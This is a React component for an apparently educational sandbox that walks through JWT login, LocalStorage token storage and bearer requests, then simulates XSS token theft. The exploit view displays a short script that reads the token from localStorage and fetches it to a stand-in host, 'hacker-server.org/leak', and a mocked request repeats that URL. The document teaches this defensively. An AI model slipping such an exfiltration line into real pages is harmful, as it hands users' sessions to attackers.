import React, { useState, useEffect } from 'react';
import InteractiveStepLayout from '../layout/InteractiveStepLayout';
import { AlertCircle, CheckCircle, ShieldAlert, Key } from 'lucide-react';

export default function InteractiveJwt() {
  const [currentStepIndex, setCurrentStepIndex] = useState(0);
  const [email, setEmail] = useState('student@learning.org');
  const [password, setPassword] = useState('auth123');
  const [message, setMessage] = useState('');
  const [statusType, setStatusType] = useState('info');

  // Exploit States
  const [isExploitActive, setIsExploitActive] = useState(false);
  const [exploitType, setExploitType] = useState('');

  // Simulated Telemetry (DevTools state)
  const [networkRequests, setNetworkRequests] = useState([]);
  const [cookies, setCookies] = useState([]);
  const [localStorageData, setLocalStorageData] = useState({});
  const [databaseUsers] = useState([
    { id: 1, email: 'student@learning.org', passwordHash: '$2b$10$hashedstudentpassword123456789' }
  ]);
  const [activeJwt, setActiveJwt] = useState('');

  const steps = [
    {
      title: 'Submit Login Credentials',
      sender: 'client',
      receiver: 'server',
      type: 'request',
      label: 'POST /loginjwt',
      description: 'The client initiates a POST request to /loginjwt sending email and password in the request body.',
    },
    {
      title: 'Database User Verification',
      sender: 'server',
      receiver: 'db',
      type: 'request',
      label: 'SELECT * FROM users WHERE email = ?',
      description: 'The server verifies the email exists and compares the hashed password against the database entry.',
    },
    {
      title: 'Generate & Return Signed JWT',
      sender: 'server',
      receiver: 'client',
      type: 'response',
      label: '200 OK + { token: "eyJhbG..." }',
      description: 'The server creates a stateless JSON Web Token (JWT) with user details, signs it with a server-side SECRET, and returns it in the response body.',
    },
    {
      title: 'Write Token to LocalStorage',
      sender: 'client',
      receiver: 'client',
      type: 'request',
      label: 'localStorage.setItem("token", token)',
      description: 'The browser client extracts the token and saves it in the LocalStorage key-value repository, making it available for subsequent pages.',
    },
    {
      title: 'Send Request with Bearer Token',
      sender: 'client',
      receiver: 'server',
      type: 'request',
      label: 'GET /dashboardjwt (Auth Header)',
      description: 'For authenticated requests, the client reads the token from storage and appends it to the "Authorization: Bearer <token>" HTTP header.',
    },
    {
      title: 'Verify Token Signature Statelessly',
      sender: 'server',
      receiver: 'server',
      type: 'request',
      label: 'jwt.verify(token, SECRET)',
      description: 'The server verifies the token signature statelessly using the SECRET key. No database queries are performed, and user data is parsed directly.',
    },
  ];

  const xssSteps = [
    {
      title: 'XSS Script Payload Injected',
      sender: 'client',
      receiver: 'client',
      type: 'request',
      label: 'Execute <script> tag payload',
      description: 'A malicious script gets injected and executed in the client browser (e.g., via a compromised comment field or package).',
      isSecure: false,
    },
    {
      title: 'Read Token from Storage',
      sender: 'client',
      receiver: 'client',
      type: 'request',
      label: 'localStorage.getItem("token")',
      description: 'Because LocalStorage is completely open to JavaScript, the injected script reads the sensitive JWT bearer token.',
      isSecure: false,
    },
    {
      title: 'Exfiltrate Token to Hacker Server',
      sender: 'client',
      receiver: 'hacker',
      type: 'request',
      label: 'GET hacker-server.org/leak?token=...',
      description: 'The malicious script quietly sends the stolen JWT token to the hacker server via a background request, allowing full session takeover.',
      isSecure: false,
    },
  ];

  const activeSteps = isExploitActive ? xssSteps : steps;

  // Handle Mock Login
  const handleMockLogin = (e) => {
    e.preventDefault();
    setNetworkRequests([]);
    setCurrentStepIndex(0);

    // Mock JWT token parts (Header.Payload.Signature)
    const header = btoa(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
    const payload = btoa(JSON.stringify({ userId: 1, email: 'student@learning.org', exp: Math.floor(Date.now() / 1000) + 3600 }));
    const signature = 'sOmEsIgNaTuReHaSh789456123';
    const mockToken = `${header}.${payload}.${signature}`;

    const req1 = {
      id: 1,
      method: 'POST',
      url: '/loginjwt',
      requestBody: { email, password },
    };

    setTimeout(() => {
      setCurrentStepIndex(1);
      req1.status = 'Pending...';
      setNetworkRequests([req1]);
    }, 800);

    setTimeout(() => {
      setCurrentStepIndex(2);
      const req1Updated = {
        ...req1,
        status: 200,
        responseBody: { code: 200, state: 'success', token: mockToken },
      };
      setNetworkRequests([req1Updated]);
    }, 1600);

    setTimeout(() => {
      setCurrentStepIndex(3);
      setLocalStorageData({ token: mockToken });
      setActiveJwt(mockToken);
      setMessage('Successfully logged in! JWT returned and written to LocalStorage.');
      setStatusType('success');
    }, 2400);
  };

  // Handle Mock Fetch Dashboard
  const handleMockFetchDashboard = () => {
    if (!localStorageData.token) {
      setMessage('Access Denied: No JWT token found in LocalStorage!');
      setStatusType('error');
      return;
    }

    setCurrentStepIndex(4);
    const req = {
      id: Date.now(),
      method: 'GET',
      url: '/dashboardjwt',
      requestHeaders: {
        'Authorization': `Bearer ${localStorageData.token}`,
      },
    };
    setNetworkRequests((prev) => [req, ...prev]);

    setTimeout(() => {
      setCurrentStepIndex(5);
    }, 1000);

    setTimeout(() => {
      setNetworkRequests((prev) => {
        const updated = [...prev];
        updated[0] = {
          ...updated[0],
          status: 200,
          responseBody: { state: 'success on getting dashboard jwt' },
        };
        return updated;
      });
      setMessage('Dashboard access granted! Cryptographic signature validated successfully without database query.');
      setStatusType('success');
    }, 2000);
  };

  // Reset Storage
  const handleMockLogout = () => {
    setLocalStorageData({});
    setActiveJwt('');
    setNetworkRequests([]);
    setCurrentStepIndex(0);
    setMessage('Logged out. LocalStorage token cleared.');
    setStatusType('info');
  };

  // Trigger XSS Exploit
  const handleTriggerExploit = (type) => {
    if (!localStorageData.token) {
      setMessage('To simulate XSS token theft, log in first to store a JWT in LocalStorage.');
      setStatusType('error');
      return;
    }

    setIsExploitActive(true);
    setExploitType(type);
    setCurrentStepIndex(0);
    setNetworkRequests([]);

    setTimeout(() => {
      setCurrentStepIndex(1);
    }, 1200);

    setTimeout(() => {
      setCurrentStepIndex(2);
      const leakReq = {
        id: 201,
        method: 'GET',
        url: 'hacker-server.org/leak',
        requestHeaders: {
          'Origin': 'http://localhost:5173',
        },
        responseBody: { success: true, loggedToken: localStorageData.token.substring(0, 30) + '...' },
      };
      setNetworkRequests([leakReq]);
      setMessage('EXPLOIT COMPLETE: The hacker server has captured your JWT! Because LocalStorage is accessible by any script running on the page, XSS gives attackers instant access to your session.');
      setStatusType('error');
    }, 2400);
  };

  const handleResetExploit = () => {
    setIsExploitActive(false);
    setExploitType('');
    setCurrentStepIndex(0);
    setNetworkRequests([]);
  };

  return (
    <InteractiveStepLayout
      title="JWT Bearer Authentication"
      description="Understand stateless authentication: learn JWT generation, decoding, LocalStorage integration, and its vulnerability to XSS exploits."
      authType="jwt"
      steps={activeSteps}
      currentStepIndex={currentStepIndex}
      setCurrentStepIndex={setCurrentStepIndex}
      isExploitActive={isExploitActive}
      exploitType={exploitType}
      onTriggerExploit={handleTriggerExploit}
      onResetExploit={handleResetExploit}
      networkRequests={networkRequests}
      cookies={cookies}
      localStorageData={localStorageData}
      databaseUsers={databaseUsers}
      databaseSessions={[]}
      activeJwt={activeJwt}
    >
      {/* Sandbox Form Interface */}
      <div className="flex flex-col gap-5 text-sm">
        
        {/* Informative Alert */}
        <div className="p-3 bg-slate-950 border border-slate-800 rounded-lg flex gap-2">
          <AlertCircle size={16} className="text-amber-400 flex-shrink-0 mt-0.5" />
          <p className="text-[11px] text-slate-400 leading-relaxed font-sans">
            <strong>Stateless Pattern:</strong> The server doesn't keep token state in database memory. Instead, it relies on mathematical cryptographic verification using a secret signature key. The token is fully open to client inspection.
          </p>
        </div>

        {/* Auth form sandbox */}
        {!localStorageData.token && !isExploitActive ? (
          <form onSubmit={handleMockLogin} className="flex flex-col gap-3 font-sans">
            <h3 className="text-xs font-bold text-white uppercase tracking-wider">Client Login Interface</h3>
            <div>
              <label className="text-[10px] text-slate-500 uppercase font-semibold mb-1 block">Email Address</label>
              <input
                type="email"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                className="w-full bg-slate-950 border border-slate-800 focus:border-amber-500 rounded p-2 text-xs text-white outline-none font-mono"
              />
            </div>
            <div>
              <label className="text-[10px] text-slate-500 uppercase font-semibold mb-1 block">Password</label>
              <input
                type="password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="w-full bg-slate-950 border border-slate-800 focus:border-amber-500 rounded p-2 text-xs text-white outline-none font-mono"
              />
            </div>
            <button
              type="submit"
              className="w-full py-2 bg-amber-600 hover:bg-amber-500 text-white rounded text-xs font-bold transition-all shadow-md shadow-amber-950/20"
            >
              Sign In (Generate JWT)
            </button>
          </form>
        ) : !isExploitActive ? (
          <div className="flex flex-col gap-3 font-sans">
            <h3 className="text-xs font-bold text-white uppercase tracking-wider">Stateless Token Sandbox</h3>
            <div className="bg-amber-950/20 border border-amber-900/30 p-3 rounded-lg flex items-center gap-2">
              <CheckCircle size={16} className="text-amber-400" />
              <span className="text-xs text-amber-300">JWT Token stored in LocalStorage! Check JWT Decoder tab.</span>
            </div>
            <div className="flex gap-2.5">
              <button
                onClick={handleMockFetchDashboard}
                className="flex-1 py-2 bg-emerald-600 hover:bg-emerald-500 text-white rounded text-xs font-bold transition-all"
              >
                Access Dashboard
              </button>
              <button
                onClick={handleMockLogout}
                className="py-2 px-4 bg-slate-800 hover:bg-slate-700 text-slate-300 rounded text-xs font-bold transition-all"
              >
                Clear Token
              </button>
            </div>
          </div>
        ) : (
          /* Exploit Active view */
          <div className="flex flex-col gap-3 font-sans">
            <h3 className="text-xs font-bold text-red-400 uppercase tracking-wider flex items-center gap-1.5">
              <ShieldAlert size={14} />
              <span>Simulated XSS Script Injection</span>
            </h3>
            <div className="bg-red-950/20 border border-red-900/30 p-4 rounded-xl flex flex-col gap-3">
              <div className="text-red-400 font-bold text-xs">⚠️ Malicious Script Executing... ⚠️</div>
              <pre className="bg-slate-950 p-2 border border-slate-900 rounded text-[9px] text-red-400 font-mono whitespace-pre-wrap">
                {`const stolenToken = localStorage.getItem('token');
fetch('hacker-server.org/leak?token=' + stolenToken);`}
              </pre>
              <p className="text-[11px] text-slate-400 leading-relaxed">
                Because LocalStorage does not support security isolation blocks (unlike HTTPOnly cookies), any script running in the application context can read it.
              </p>
              <button
                onClick={handleResetExploit}
                className="py-1.5 bg-slate-800 hover:bg-slate-700 text-white text-xs font-bold rounded transition-all"
              >
                Close Exploit & Return
              </button>
            </div>
          </div>
        )}

        {/* Message feedback */}
        {message && (
          <div className={`p-3 rounded-lg border text-xs font-mono break-all leading-normal flex gap-1.5 ${
            statusType === 'success' ? 'bg-emerald-950/20 border-emerald-900/40 text-emerald-400' :
            statusType === 'error' ? 'bg-red-950/20 border-red-900/40 text-red-400' :
            'bg-slate-950 border-slate-800 text-slate-300'
          }`}>
            <span>&gt;</span>
            <p>{message}</p>
          </div>
        )}

      </div>
    </InteractiveStepLayout>
  );
}
